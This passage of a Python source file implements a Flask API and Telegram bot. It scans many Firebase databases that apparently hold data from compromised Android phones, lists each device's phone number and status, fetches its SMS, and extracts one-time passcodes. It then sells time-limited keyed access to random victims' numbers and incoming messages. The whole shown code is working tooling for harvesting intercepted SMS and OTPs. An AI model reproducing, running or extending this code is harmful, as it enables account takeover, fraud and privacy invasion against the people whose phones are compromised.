    rec = get_user(uid)
    if not rec:
        return False
    upsert_user(uid, access_started_at=time.time(),
                hours=float(rec.get("hours") or FREE_HOURS))
    return True


def fmt_hours(hours: float) -> str:
    try:
        h = float(hours or 0)
    except Exception:
        h = 0.0
    if h >= 24 and h % 24 == 0:
        d = int(h // 24)
        return "1 Day" if d == 1 else "%d Days" % d
    if h == int(h):
        h = int(h)
        return "1 Hour" if h == 1 else "%d Hours" % h
    return "%.1f Hours" % h


def fmt_remaining(seconds: float) -> str:
    seconds = max(0, int(seconds))
    h, rem = divmod(seconds, 3600)
    m, s = divmod(rem, 60)
    if h:
        return "%dh %02dm" % (h, m)
    if m:
        return "%dm %02ds" % (m, s)
    return "%ds" % s


def _sign(body: str) -> str:
    return hmac.new(SECRET, body.encode(), hashlib.sha256).hexdigest()[:32]


def make_token(key: str, device: str) -> str:
    exp = int(time.time() + TOKEN_TTL_HOURS * 3600)
    body = "%s|%s|%d" % (normalize_key(key), device, exp)
    return "%s|%s" % (body, _sign(body))


def read_token(token: str) -> dict | None:
    parts = (token or "").split("|")
    if len(parts) != 4:
        return None
    key, device, exp, sig = parts
    body = "%s|%s|%s" % (key, device, exp)
    if not hmac.compare_digest(_sign(body), sig):
        return None
    try:
        if int(exp) < time.time():
            return None
    except ValueError:
        return None
    return {"key": key, "device": device, "exp": int(exp)}


def device_fp(raw: str) -> str:
    return hashlib.sha256((raw or "anon").encode()).hexdigest()[:12].upper()


# ==============================================================================
#  FIREBASE READER
# ==============================================================================

_LOOP: asyncio.AbstractEventLoop | None = None
_LOOP_LOCK = threading.Lock()


def get_loop() -> asyncio.AbstractEventLoop:
    global _LOOP
    with _LOOP_LOCK:
        if _LOOP is None or _LOOP.is_closed():
            _LOOP = asyncio.new_event_loop()
            threading.Thread(target=_LOOP.run_forever, name="loop",
                             daemon=True).start()
        return _LOOP


def run_coro(coro, timeout: float = 90):
    return asyncio.run_coroutine_threadsafe(coro, get_loop()).result(timeout=timeout)


def outbound_proxy():
    for key in ("HTTPS_PROXY", "https_proxy", "ALL_PROXY", "all_proxy",
                "HTTP_PROXY", "http_proxy"):
        val = os.environ.get(key)
        if val:
            return val
    return None


_HTTP_SESSIONS: dict[int, aiohttp.ClientSession] = {}


async def http() -> aiohttp.ClientSession:
    loop = asyncio.get_running_loop()
    key = id(loop)
    sess = _HTTP_SESSIONS.get(key)
    if sess is None or sess.closed:
        sess = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=NODE_TIMEOUT),
            headers={"User-Agent": "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 "
                                   "(KHTML, like Gecko) Chrome/122 Mobile Safari/537.36"},
            connector=aiohttp.TCPConnector(limit=120, ttl_dns_cache=300),
        )
        _HTTP_SESSIONS[key] = sess
    return sess


async def fb_get(url: str, max_bytes: int = 3_000_000):
    try:
        sess = await http()
        async with sess.get(url, proxy=outbound_proxy()) as resp:
            if resp.status != 200:
                return None
            raw = await resp.content.read(max_bytes + 1)
            if len(raw) > max_bytes:
                return None
            try:
                return json.loads(raw)
            except Exception:
                return None
    except Exception:
        return None


def endpoint(base: str, path: str = "", query: str = "") -> str:
    url = base.rstrip("/")
    if path:
        url += "/" + path.strip("/")
    url += ".json"
    if query:
        url += "?" + query
    return url


def pick(info: dict, *keys):
    for k in keys:
        v = info.get(k)
        if v not in (None, "", "-", 0, "0"):
            return v
    return None


def clean_number(raw) -> str:
    digits = re.sub(r"\D", "", str(raw or ""))
    if len(digits) == 12 and digits.startswith("91"):
        digits = digits[2:]
    elif len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]
    if len(digits) == 10 and digits[0] in "6789":
        return digits
    return ""


def device_name(info: dict, cid: str) -> str:
    v = pick(info, "modelName", "model", "deviceName", "name", "brand")
    return str(v).strip() if v else str(cid)[:18]


def msg_body(m: dict) -> str:
    v = pick(m, "body", "message", "msg", "text", "content", "sms", "smsBody",
             "messageBody", "SMS", "msgBody")
    return str(v).strip() if v else ""


def msg_sender(m: dict) -> str:
    v = pick(m, "sender", "from", "address", "number", "originatingAddress", "fromNumber")
    return str(v).strip() if v else ""


def msg_time(m: dict, fallback: str = "") -> str:
    for k in ("time", "timestamp", "date", "receivedAt", "ts"):
        v = m.get(k)
        if v:
            try:
                ts = float(v)
                if ts > 1e11:
                    ts /= 1000.0
                return datetime.fromtimestamp(ts).strftime("%d %b · %H:%M")
            except (TypeError, ValueError):
                return str(v)[:24]
    if fallback:
        try:
            ts = float(fallback)
            if ts > 1e11:
                ts /= 1000.0
            return datetime.fromtimestamp(ts).strftime("%d %b · %H:%M")
        except (TypeError, ValueError):
            pass
    return ""


def extract_otp(body: str) -> str:
    m = re.search(r"\b(\d{4,8})\b", body or "")
    return m.group(1) if m else ""


def sort_token(k):
    s = str(k)
    try:
        return (0, int(s), "")
    except (TypeError, ValueError):
        return (1, 0, s)


def newest(msgs, limit: int = SMS_LIMIT):
    if isinstance(msgs, list):
        pairs = [(str(i), v) for i, v in enumerate(msgs) if isinstance(v, dict)]
        return pairs[-limit:][::-1]
    if not isinstance(msgs, dict):
        return []
    keys = sorted(msgs.keys(), key=sort_token, reverse=True)
    out = []
    for k in keys[:limit]:
        if isinstance(msgs.get(k), dict):
            out.append((str(k), msgs[k]))
    return out


async def fetch_clients(node: str, sem: asyncio.Semaphore):
    async with sem:
        alive = False
        for path in ("clients", "devices"):
            data = await fb_get(endpoint(node, path,
                                         'orderBy="$key"&limitToLast=%d' % MAX_PER_NODE))
            if data is not None:
                alive = True
            if isinstance(data, dict) and data:
                return data, True
        for path in ("clients", "devices"):
            data = await fb_get(endpoint(node, path), max_bytes=1_200_000)
            if data is not None:
                alive = True
            if isinstance(data, dict) and data:
                return data, True
        return {}, alive


_PHONE_FIELDS = ("number", "phone", "phoneNumber", "mobNo", "mob_no", "mobile",
                 "to", "fromNumber", "sender", "address", "simNumber")
_NESTED_BOXES = ("sendSms", "sendsms", "send_sms", "command", "commands",
                 "action", "webhookEvent", "smsCommand", "sms", "device",
                 "info", "sim", "simInfo", "details", "data")


def nested_number(info: dict) -> str:
    if not isinstance(info, dict):
        return ""
    for box in _NESTED_BOXES:
        v = info.get(box)
        if not isinstance(v, dict):
            continue
        for f in _PHONE_FIELDS:
            got = clean_number(v.get(f))
            if got:
                return got
        for deeper in v.values():
            if isinstance(deeper, dict):
                for f in _PHONE_FIELDS:
                    got = clean_number(deeper.get(f))
                    if got:
                        return got
    for f in _PHONE_FIELDS:
        got = clean_number(info.get(f))
        if got:
            return got
    return ""


def _truthy(v) -> bool:
    return v is True or str(v).strip().lower() in ("true", "1", "online", "on",
                                                   "active", "connected")


def _recent(v, hours: float = 2.0) -> bool:
    try:
        ts = float(v)
    except (TypeError, ValueError):
        return False
    if ts > 1e11:
        ts /= 1000.0
    return abs(time.time() - ts) < hours * 3600


async def scan_node(node: str, sem: asyncio.Semaphore):
    clients, alive = await fetch_clients(node, sem)
    if not alive:
        return None
    if not isinstance(clients, dict):
        return []
    nid = node_id(node)
    label = node_label(node)
    out = []
    for cid, info in clients.items():
        if not isinstance(info, dict):
            continue
        number = clean_number(pick(info, "mobNo", "mob_no", "mobile", "phoneNumber",
                                   "phone", "number")) or nested_number(info)
        raw = info
        battery = pick(raw, "battery", "batteryLevel", "batteryPercentage")
        try:
            if isinstance(battery, str):
                battery = int(re.sub(r"\D", "", battery) or 0)
        except ValueError:
            battery = 0
        out.append({
            "id": "%s:%s" % (nid, cid), "cid": str(cid), "node": nid,
            "panel": label, "name": device_name(info, str(cid)),
            "number": number,
            "online": (_truthy(info.get("status")) or _truthy(info.get("online"))
                       or _recent(pick(raw, "lastMessageTime", "lastSeen",
                                       "last_seen", "updatedAt", "timestamp"))),
            "model": str(pick(raw, "modelName", "model", "deviceName") or "—"),
            "android": str(pick(raw, "android", "androidVersion", "os", "sdk") or "—"),
            "network": str(pick(raw, "network", "operator", "sim", "carrier") or "—"),
            "battery": int(battery) if battery else 0,
            "last_seen": str(pick(raw, "lastSeen", "updatedAt", "last_seen") or ""),
        })
        if len(out) >= MAX_PER_NODE:
            break
    return out


_cache_lock = threading.RLock()
_cache = {"devices": {}, "nodes": {}, "ts": 0.0, "scanned_at": "",
          "node_count": 0, "ok_nodes": 0}


_dead_nodes: dict[str, float] = {}
DEAD_TTL = 6 * 3600
SCAN_BATCH = 48


async def scan_all(nodes: list[str], recheck_dead: bool = False,
                   concurrency: int = 0) -> dict:
    now = time.time()
    active = [n for n in nodes
              if recheck_dead or _dead_nodes.get(n, 0) <= now - DEAD_TTL]
    skipped = len(nodes) - len(active)

    sem = asyncio.Semaphore(int(concurrency or SCAN_CONCURRENCY))
    devices: dict[str, dict] = {}
    per_node: dict[str, int] = {}
    ok = 0
    for start in range(0, len(active), SCAN_BATCH):
        chunk = active[start:start + SCAN_BATCH]
        results = await asyncio.gather(*[scan_node(n, sem) for n in chunk],
                                       return_exceptions=True)
        for node, res in zip(chunk, results):
            if isinstance(res, Exception) or res is None:
                per_node[node] = 0
                if not isinstance(res, Exception):
                    _dead_nodes[node] = time.time()
                continue
            _dead_nodes.pop(node, None)
            if res:
                ok += 1
            per_node[node] = len(res)
            for d in res:
                devices[d["id"]] = d
        gc.collect()
    return {"devices": devices, "per_node": per_node, "ok_nodes": ok,
            "skipped": skipped}


def refresh_cache(force: bool = False) -> dict:
    with _cache_lock:
        fresh = (time.time() - _cache["ts"]) < SCAN_INTERVAL
        if fresh and not force and _cache["devices"]:
            return _cache
    nodes = live_nodes()
    started = time.time()
    data = run_coro(scan_all(nodes), timeout=240)
    devices = data["devices"]
    if len(devices) > MAX_DEVICES:
        ordered = sorted(devices.values(), key=lambda d: (not d["online"], not d["number"]))
        devices = {d["id"]: d for d in ordered[:MAX_DEVICES]}
        log("device cache capped at %d (found %d)" % (MAX_DEVICES, len(data["devices"])))
    with _cache_lock:
        _cache["devices"] = devices
        _cache["nodes"] = data["per_node"]
        _cache["ok_nodes"] = data["ok_nodes"]
        _cache["node_count"] = len(nodes)
        _cache["ts"] = time.time()
        _cache["scanned_at"] = datetime.now().strftime("%H:%M:%S")
        _cache["cost"] = round(time.time() - started, 1)
        _cache["skipped"] = data.get("skipped", 0)
        return _cache


_scan_busy = threading.Lock()


def merge_nodes_now(urls: list[str]) -> dict:
    nodes = []
    for u in (urls or []):
        n = normalize_node(u)
        if n and n not in nodes:
            nodes.append(n)
    if not nodes:
        return {"nodes": 0, "devices": 0, "added": 0, "live": 0, "per_node": {}}
    nodes = nodes[:120]
    try:
        data = run_coro(scan_all(nodes, recheck_dead=True), timeout=180)
    except Exception as exc:
        log("merge scan failed: %s" % exc)
        return {"nodes": len(nodes), "devices": 0, "added": 0, "live": 0,
                "per_node": {}, "error": str(exc)[:120]}
    found = data.get("devices") or {}
    per_node = data.get("per_node") or {}
    with _cache_lock:
        before = len(_cache["devices"])
        _cache["devices"].update(found)
        _cache.setdefault("nodes", {}).update(per_node)
        _cache["node_count"] = len(load_nodes())
        _cache["scanned_at"] = datetime.now().strftime("%H:%M:%S")
        _cache["merged_at"] = time.time()
        after = len(_cache["devices"])
    return {"nodes": len(nodes), "devices": len(found), "added": after - before,
            "live": sum(1 for v in per_node.values() if v),
            "per_node": per_node}


def _kick_refresh(max_age: int = 300) -> None:
    with _cache_lock:
        age = time.time() - float(_cache.get("ts") or 0)
    if age < max_age:
        return
    if not _scan_busy.acquire(blocking=False):
        return

    def _run():
        try:
            refresh_cache(force=True)
        except Exception as exc:
            log("bg refresh: %s" % exc)
        finally:
            _scan_busy.release()

    threading.Thread(target=_run, name="bgscan", daemon=True).start()


async def fetch_sms(node_url: str, cid: str, limit: int = SMS_LIMIT) -> list[dict]:
    data = await fb_get(endpoint(node_url, "messages/%s" % cid,
                                 'orderBy="$key"&limitToLast=%d' % limit))
    if data is None:
        data = await fb_get(endpoint(node_url, "messages/%s" % cid))
    out = []
    for k, m in newest(data, limit):
        body = msg_body(m)
        out.append({
            "id": k, "sender": msg_sender(m) or "UNKNOWN", "body": body,
            "otp": extract_otp(body), "time": msg_time(m, k),
            "full_time": str(m.get("time") or m.get("timestamp") or ""),
        })
    return out


# ==============================================================================
#  WEB  ·  FLASK API
# ==============================================================================

app = Flask(__name__, static_folder=None)
app.config["JSON_SORT_KEYS"] = False


def _json(payload, status: int = 200):
    resp = jsonify(payload)
    resp.headers["Cache-Control"] = "no-store"
    resp.headers["X-Content-Type-Options"] = "nosniff"
    resp.status_code = status
    return resp


def _session():
    header = request.headers.get("Authorization", "")
    token = header[7:].strip() if header.lower().startswith("bearer ") else ""
    if not token:
        return None, _json({"ok": False, "error": "missing_token"}, 401)
    sess = read_token(token)
    if not sess:
        return None, _json({"ok": False, "error": "session_expired"}, 401)
    rec = find_key(sess["key"])
    if not rec or rec.get("revoked"):
        return None, _json({"ok": False, "error": "key_revoked"}, 401)
    uid = int(rec.get("user_id") or 0)
    state = access_state(uid)
    if state.get("banned"):
        return None, _json({"ok": False, "error": "banned"}, 403)
    if not state["valid"]:
        return None, _json({"ok": False, "error": "expired",
                            "remaining": 0, "messages": "Access window finished"}, 401)
    with _lock:
        db = load_keys()
        if sess["key"] in db:
            db[sess["key"]]["last_used"] = time.time()
            db[sess["key"]]["uses"] = int(db[sess["key"]].get("uses") or 0) + 1
            save_keys(db)
    return {"uid": uid, "key": sess["key"], "device": sess["device"],
            "record": rec, "state": state}, None


def _device_list():
    with _cache_lock:
        return list(_cache["devices"].values()), _cache


def _shape(d: dict) -> dict:
    return {
        "id": d["id"], "name": d["name"], "number": d["number"],
        "online": d["online"], "panel": d["panel"], "model": d["model"],
        "android": d["android"], "network": d["network"],
        "battery": d["battery"], "last_seen": d["last_seen"],
    }


@app.after_request
def _headers(resp):
    resp.headers.pop("X-Frame-Options", None)
    resp.headers.setdefault("Content-Security-Policy", "frame-ancestors *")
    resp.headers.setdefault("Referrer-Policy", "no-referrer")
    resp.headers.setdefault("Access-Control-Allow-Origin", "*")
    resp.headers.setdefault("Access-Control-Allow-Headers", "Content-Type, Authorization")
    resp.headers.setdefault("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
    resp.headers.setdefault("Access-Control-Max-Age", "86400")
    return resp


@app.route("/api/<path:_any>", methods=["OPTIONS"])
def _api_preflight(_any):
    return ("", 204)


@app.get("/")
def index():
    if not os.path.exists(INDEX_FILE):
        return Response("index.html is missing next to app.py", status=500,
                        mimetype="text/plain")
    resp = send_file(INDEX_FILE, mimetype="text/html")
    resp.headers["Cache-Control"] = "no-store, max-age=0"
    return resp


@app.get("/favicon.ico")
def favicon():
    return Response(status=204)


@app.get("/api/health")
def health():
    with _cache_lock:
        devs = len(_cache["devices"])
        scanned = _cache["scanned_at"]
    return _json({
        "ok": True, "service": BRAND, "version": "11.0",
        "nodes": len(load_nodes()), "devices": devs,
        "scanned_at": scanned, "ts": int(time.time()),
    })


@app.get("/api/nodes")
def api_nodes():
    nodes = load_nodes()
    return _json({
        "ok": True, "count": len(nodes),
        "at": int(_node_sync["at"] or time.time()),
        "nodes": [{"id": node_id(u), "url": u, "tag": node_label(u)}
                  for u in nodes],
    })


@app.post("/api/nodes/add")
def api_nodes_add():
    body = request.get_json(silent=True) or {}
    urls = body.get("urls") or []
    if isinstance(urls, str):
        urls = extract_nodes(urls) or [urls]
    if not urls:
        return _json({"ok": False, "error": "no_urls"}, 400)
    added, total = add_nodes(urls)
    try:
        merge_nodes_now(urls)
    except Exception:
        pass
    return _json({"ok": True, "added": added, "total": total})


@app.post("/api/nodes/delete")
def api_nodes_delete():
    body = request.get_json(silent=True) or {}
    url_or_id = str(body.get("url") or body.get("id") or "").strip()
    if not url_or_id:
        return _json({"ok": False, "error": "no_url"}, 400)
    nodes = load_nodes()
    target = None
    for u in nodes:
        if u == url_or_id or node_id(u) == url_or_id:
            target = u
            break
    if not target:
        return _json({"ok": False, "error": "not_found"}, 404)
    ok = remove_node(target)
    return _json({"ok": bool(ok), "removed": target})


@app.post("/api/verify")
def api_verify():
    body = request.get_json(silent=True) or {}
    key = normalize_key(body.get("key") or "")
    device = (body.get("device") or "").strip()[:64] or "web-" + device_fp(
        request.remote_addr or "anon")
    if not key:
        return _json({"ok": False, "error": "key_required"}, 400)

    rec = find_key(key)
    if not rec:
        return _json({"ok": False, "error": "invalid_key"}, 404)
    if rec.get("revoked"):
        return _json({"ok": False, "error": "key_revoked"}, 403)

    uid = int(rec.get("user_id") or 0)
    bound = (rec.get("device") or "").strip()
    if bound and bound != device:
        return _json({"ok": False, "error": "device_locked",
                      "hint": "This key is linked to another device"}, 403)

    urec0 = get_user(uid) or {}
    u_bound = (urec0.get("device") or "").strip()
    if u_bound and u_bound != device:
        return _json({"ok": False, "error": "device_locked",
                      "hint": "This key is already linked to another device. "
                              "Ask the owner to unlock it."}, 403)

    state = access_state(uid)
    if state.get("banned"):
        return _json({"ok": False, "error": "banned"}, 403)
    if state.get("started") and not state["valid"]:
        return _json({"ok": False, "error": "expired",
                      "messages": "Your 3 hour access window has finished"}, 403)

    users = load_users()
    urec = users.get(str(uid))
    if not isinstance(urec, dict):
        urec = upsert_user(uid)
    if not float(urec.get("access_started_at") or 0.0):
        upsert_user(uid, access_started_at=time.time(),
                    hours=float(urec.get("hours") or FREE_HOURS))
    state = access_state(uid)

    if not bound:
        db = load_keys()
        if key in db:
            db[key]["device"] = device
            db[key]["last_used"] = time.time()
            save_keys(db)
    if not u_bound:
        upsert_user(uid, device=device)

    token = make_token(key, device)
    return _json({
        "ok": True, "token": token, "key": key, "device": device,
        "remaining": round(state["remaining"], 1),
        "expires_at": int(time.time() + state["remaining"]),
        "plan": {"hours": state["hours"], "kind": rec.get("kind") or "free"},
        "user": {"uid": uid, "username": rec.get("username") or ""},
    })


@app.get("/api/me")
def api_me():
    ctx, err = _session()
    if err:
        return err
    rec = ctx["record"]
    uid = ctx["uid"]
    urec = get_user(uid)
    ref_link = "https://t.me/%s?start=ref_%d" % (BOT_USERNAME or "your_bot", uid)
    return _json({
        "ok": True, "key": rec.get("key"), "device": ctx["device"],
        "uid": uid, "username": rec.get("username") or "",
        "remaining": round(ctx["state"]["remaining"], 1),
        "expires_at": int(time.time() + ctx["state"]["remaining"]),
        "plan": {"hours": ctx["state"]["hours"], "kind": rec.get("kind") or "free"},
        "started_at": int(urec.get("access_started_at") or 0),
        "referral": {"link": ref_link, "count": len(urec.get("refs") or []),
                     "bonus_minutes": REF_BONUS_MINUTES},
    })


@app.get("/api/stats")
def api_stats():
    ctx, err = _session()
    if err:
        return err
    devices, cache = _device_list()
    online = sum(1 for d in devices if d["online"])
    with_number = sum(1 for d in devices if d["number"])
    online_numbers = sum(1 for d in devices if d["number"] and d["online"])
    return _json({
        "ok": True, "total": len(devices), "online": online,
        "offline": len(devices) - online, "with_number": with_number,
        "online_numbers": online_numbers, "nodes": cache["node_count"],
        "nodes_live": cache["ok_nodes"], "scanned_at": cache["scanned_at"],
        "scan_seconds": cache.get("cost", 0),
        "remaining": round(ctx["state"]["remaining"], 1),
    })


@app.get("/api/devices")
def api_devices():
    ctx, err = _session()
    if err:
        return err
    _kick_refresh()
    q = (request.args.get("q") or "").strip().lower()
    mode = (request.args.get("mode") or "all").lower()
    only_numbers = request.args.get("numbers") in ("1", "true", "yes")
    try:
        limit = min(200, max(1, int(request.args.get("limit", "60"))))
        offset = max(0, int(request.args.get("offset", "0")))
    except ValueError:
        limit, offset = 60, 0

    devices, cache = _device_list()
    items = devices
    if mode == "online":
        items = [d for d in items if d["online"]]
    elif mode == "numbers":
        items = [d for d in items if d["number"]]
    if only_numbers:
        items = [d for d in items if d["number"]]
    if q:
        items = [d for d in items
                 if q in d["number"] or q in d["name"].lower()
                 or q in d["panel"].lower() or q in d["cid"].lower()]

    items = sorted(items, key=lambda d: (not d["online"], not bool(d["number"]),
                                         -int(d["battery"] or 0)))
    page = items[offset:offset + limit]
    return _json({
        "ok": True, "total": len(items), "offset": offset, "limit": limit,
        "has_more": offset + limit < len(items),
        "scanned_at": cache["scanned_at"],
        "items": [_shape(d) for d in page],
    })


@app.post("/api/generate")
def api_generate():
    ctx, err = _session()
    if err:
        return err
    devices, _cacheinfo = _device_list()
    pool = [d for d in devices if d["number"] and d["online"]] or \
           [d for d in devices if d["number"]]
    if not pool:
        return _json({"ok": False, "error": "no_numbers"}, 200)
    d = random.choice(pool)
    return _json({"ok": True, "device": _shape(d),
                  "remaining": round(ctx["state"]["remaining"], 1)})


@app.get("/api/sms")
def api_sms():
    ctx, err = _session()
    if err:
        return err
    dev_id = (request.args.get("device") or "").strip()
    devices = _cache["devices"]
    d = devices.get(dev_id)
    if not d:
        return _json({"ok": False, "error": "device_not_found"}, 404)
    nodes = load_nodes()
    url = None
    for n in nodes:
        if node_id(n) == d["node"]:
            url = n
            break
    if not url:
        return _json({"ok": False, "error": "node_offline"}, 404)
    try:
        msgs = run_coro(fetch_sms(url, d["cid"], SMS_LIMIT), timeout=45)
    except Exception:
        msgs = []
    try:
        admin_ext.log_sms(DATA_DIR, ctx["uid"], d, msgs)
    except Exception:
        pass
    return _json({"ok": True, "device": _shape(d), "messages": msgs,
                  "count": len(msgs)})


@app.post("/api/refresh")
def api_refresh():
    ctx, err = _session()
    if err:
        return err
    try:
        cache = refresh_cache(force=True)
    except Exception:
        return _json({"ok": False, "error": "scan_failed"}, 503)
    online = sum(1 for d in cache["devices"].values() if d["online"])
    return _json({"ok": True, "total": len(cache["devices"]), "online": online,
                  "nodes": cache["node_count"], "scanned_at": cache["scanned_at"]})


def run_web(host: str = "0.0.0.0"):
    app.run(host=host, port=PORT, threaded=True, use_reloader=False)


BOT_USERNAME = DEFAULT_BOT_USERNAME


# ==============================================================================
#  TELEGRAM BOT
# ==============================================================================

EMOJI = {
    "check": ("6267008582294705964", "✅"), "check2": ("6267008582294705964", "✅"),
    "tick": ("6147460667281511517", "✔️"), "tick2": ("6147460667281511517", "✔️"),
    "cross": ("6267000941547885720", "❌"), "dislike": ("6267000941547885720", "👎"),
    "warn": ("5447644880824181073", "⚠️"), "bang": ("5463021280355705884", "❗️"),
    "lock": ("4954173999169930309", "🔒"), "unlock": ("4954173999169930309", "🔓"),
    "cool": ("5330066942755615469", "😎"), "key": ("5454386656628991407", "🔑"),
    "verified": ("5309928798882395910", "👑"), "crown": ("5309928798882395910", "👑"),
    "shield": ("5309928798882395910", "🛡"), "gem": ("6147524086768604985", "💎"),
    "diamond": ("6264791387032523779", "💎"), "diamond2": ("6264791387032523779", "💎"),
    "money": ("6235459831302460476", "💰"), "moneybag": ("6235459831302460476", "💰"),
    "moneyfly": ("6235445786759402354", "💸"), "money_fly": ("6235445786759402354", "💸"),
    "cash": ("6235445786759402354", "💸"), "dollar": ("5409048419211682843", "💵"),
    "clock": ("5985616167740379273", "🕐"), "alarm": ("5985616167740379273", "⏰"),
    "loading": ("5386367538735104399", "⏳"), "fire": ("5424972470023104089", "🔥"),
    "fire2": ("5424972470023104089", "🔥"), "zap": ("6235259956409408282", "⚡"),
    "rocket": ("6235259956409408282", "🚀"), "comet": ("6235259956409408282", "☄️"),
    "boom": ("5276032951342088188", "💥"), "spark": ("5276032951342088188", "✨"),
    "orb": ("6235361334817464637", "🔮"), "candle": ("5451882707875276247", "🕯"),
    "smile": ("5461117441612462242", "🙂"), "grimace": ("5461117441612462242", "😬"),
    "clown": ("5461117441612462242", "🤡"), "skull": ("6147902731085420231", "💀"),
    "unamused": ("6235572922086331108", "😒"), "star": ("6235475653961979149", "⭐"),
    "gift": ("5442939099906325301", "🎁"), "eyes": ("5210956306952758910", "👀"),
    "thumb": ("6242217932277946089", "👍"), "heart": ("6242217932277946089", "❤️"),
    "speech": ("5443038326535759644", "💬"), "thought": ("5467538555158943525", "💭"),
    "chart": ("5244837092042750681", "📈"), "top": ("6244416495971996312", "🔝"),
    "arrow": ("6147815573314082674", "👉"), "phone": ("6235478849417647339", "📱"),
    "green": ("5980930633298350051", "🟢"), "red": ("6267000941547885720", "🔴"),
    "gun": ("6238007481348397469", "🔫"), "telegram": ("6244678063775289843", "⚡"),
    "credit": ("5472250091332993630", "💳"), "giftbox": ("5442939099906325301", "🎁"),
    "love": ("5451882707875276247", "❤️"), "gem2": ("6147524086768604985", "💎"),
    "bolt": ("5039579582764680065", "⚡"), "hour": ("5902050947567194830", "⌛"),
    "plug": ("5828049232287767432", "🔌"), "person": ("5202216593966244027", "👤"),
    "mobile": ("5309928798882395910", "📱"), "free": ("5084613633418199991", "🆓"),
    "cashbag": ("6010247152347911150", "💰"), "hot": ("5424972470023104089", "🔥"),
    "sync": ("6129801569941592173", "🔄"), "launch": ("5359664288241829619", "🚀"),
    "wave": ("6044079404307452322", "👋"), "music": ("5461117441612462242", "🎵"),
    "sparkle": ("6044105320140118674", "✨"), "guard": ("6044260346984665434", "🛡"),
    "stats2": ("6129801569941592173", "📊"), "link": ("6084584811379299518", "🔗"),
    "moneyout": ("5472250091332993630", "💸"), "ok": ("6293973469310750476", "✅"),
    "like": ("6122823747029176731", "👍"), "chat": ("5443038326535759644", "💬"),
    "look": ("5933785498844666810", "👀"), "rocket2": ("5359664288241829619", "🚀"),
    "cam": ("6147565374289220368", "📸"), "bird": ("6147815573314082674", "🐦"),
    "angry": ("6147902731085420231", "💀"), "hundred": ("6235459831302460476", "💯"),
    "robot": ("6235445786759402354", "🤖"), "phone2": ("5406809207947142040", "📲"),
    "mega": ("6010247152347911150", "📣"), "tools": ("6235572922086331108", "🛠"),
    "brain": ("5226639745106330551", "🧠"), "shield2": ("6044260346984665434", "🛡"),
    "gear": ("5828049232287767432", "⚙️"), "folder": ("6235475653961979149", "📁"),
    "dev": ("5202216593966244027", "👨‍💻"), "dead": ("6147902731085420231", "💀"),
    "abc": ("6235478849417647339", "🔤"), "king": ("6010403703905850569", "👑"),
    "dir": ("6235361334817464637", "🔮"), "chain": ("6084584811379299518", "⛓️"),
    "sim": ("5406809207947142040", "📲"), "money3": ("5472250091332993630", "💵"),
    "key2": ("5454386656628991407", "🔑"), "clock2": ("5985616167740379273", "⏰"),
    "warn2": ("5447644880824181073", "⚠️"), "star2": ("6235475653961979149", "⭐"),
    "eyes2": ("5210956306952758910", "👀"), "zap2": ("6235259956409408282", "⚡"),
    "crown2": ("6010403703905850569", "👑"), "alert": ("5463021280355705884", "❗"),
    "ok2": ("6244510079014409289", "✅"), "verify": ("6235478849417647339", "✅"),
}


PREMIUM = {"text": True, "icons": True, "checked": False}
EMOJI_OK: set[str] = set()
EMOJI_BY_ID: dict[str, str] = {}

RULE = "\u2501" * 15
BANNER_URL = (os.environ.get("BANNER_URL")
              or ((PUBLIC_URL + "/assets/banner.jpg") if PUBLIC_URL else ""))
DOT = "\u2022"

SUPPORT_BLOCK = (
    '<tg-emoji emoji-id="6242217932277946089">\U0001f44d</tg-emoji>'
    '<b> \u1d05\u1d07\u1d20\u1d07\u029f\u1d0f\u1d18\u1d07\u0280\ua731 &amp; \u1d0f\u1d21\u0274\u1d07\u0280</b>\n\n'
    '<tg-emoji emoji-id="6244510079014409289">\u2705</tg-emoji>'
    '<b> \u1d0d\u1d00\u026a\u0274 \u1d05\u1d07\u1d20</b> \u00bb '
    '<a href="https://t.me/TheErenEra">\U0001d4EE\U0001d4FD\U0001d4F7\U0001d4EE\U0001d4F7\U0001d4EE\U0001d4F7\U0001d4EE</a>'
    '  \u1b44\U0001302a <tg-emoji emoji-id="5462935376714802451">\u26a0\ufe0f</tg-emoji>\n'
    '<tg-emoji emoji-id="6235478849417647339">\u2705</tg-emoji>'
    '<b> \u029f\u026a\u0274\u1d0b</b> \u00bb '
    '<a href="https://t.me/PagaLOtpAiBot/OtpAi">tap to open</a> '
    '<tg-emoji emoji-id="6242498410822244114">\U0001f381</tg-emoji>\n'
    '<tg-emoji emoji-id="6147565374289220368">\u2705</tg-emoji>'
    '<b> \ua731\u1d1c\u1d18\u1d18\u1d0f\u0280\u1d1b</b> \u00bb '
    '\u1d00\u029f\u1d21\u1d00\u028f\ua731 \u1d00\u1d04\u1d1b\u1d0f\u1d20\u1d07'
)


def tone_rows(rows):
    flat = [b for r in rows for b in r]
    n = len(flat)
    if not n:
        return rows
    head = min(4, n)
    rest = n - head
    danger_end = head + (rest + 1) // 2
    for i, b in enumerate(flat):
        if i < head:
            b["style"] = STYLE["primary"]
        elif i < danger_end:
            b["style"] = STYLE["danger"]
        else:
            b["style"] = STYLE["success"]
    return rows

_TG_EMOJI_RE = re.compile(r'<tg-emoji emoji-id="\d+">(.*?)</tg-emoji>', re.S)


def _tg(cid: str, ch: str) -> str:
    if PREMIUM["text"] and (not EMOJI_OK or cid in EMOJI_OK):
        return '<tg-emoji emoji-id="%s">%s</tg-emoji>' % (cid, ch)
    return ch


def pe(key: str, fb: str = "\u25c8") -> str:
    e = EMOJI.get(key)
    if not e:
        return fb
    cid = e[0]
    return _tg(cid, EMOJI_BY_ID.get(cid) or e[1])


def bar(pct: float, width: int = 10) -> str:
    try:
        pct = max(0.0, min(1.0, float(pct or 0.0)))
    except Exception:
        pct = 0.0
    filled = int(round(pct * width))
    return "\u25b0" * filled + "\u25b1" * (width - filled)


def plain(text: str) -> str:
    return _TG_EMOJI_RE.sub(r"\1", text or "")


API_BASE = "https://api.telegram.org/bot%s/" % BOT_TOKEN if BOT_TOKEN else ""
ICON_OK = True


async def tg(method: str, **params):
    if not API_BASE:
        return {"ok": False, "description": "no token"}
    sess = await http()
    try:
        async with sess.post(API_BASE + method, json=params,
                             proxy=outbound_proxy(),
                             timeout=aiohttp.ClientTimeout(total=35)) as resp:
            return await resp.json(content_type=None)
    except Exception as exc:
        return {"ok": False, "description": str(exc)}


ICON_FOR = {
    "gen": "bolt", "pl": "dir", "dv": "phone2", "sms": "speech",
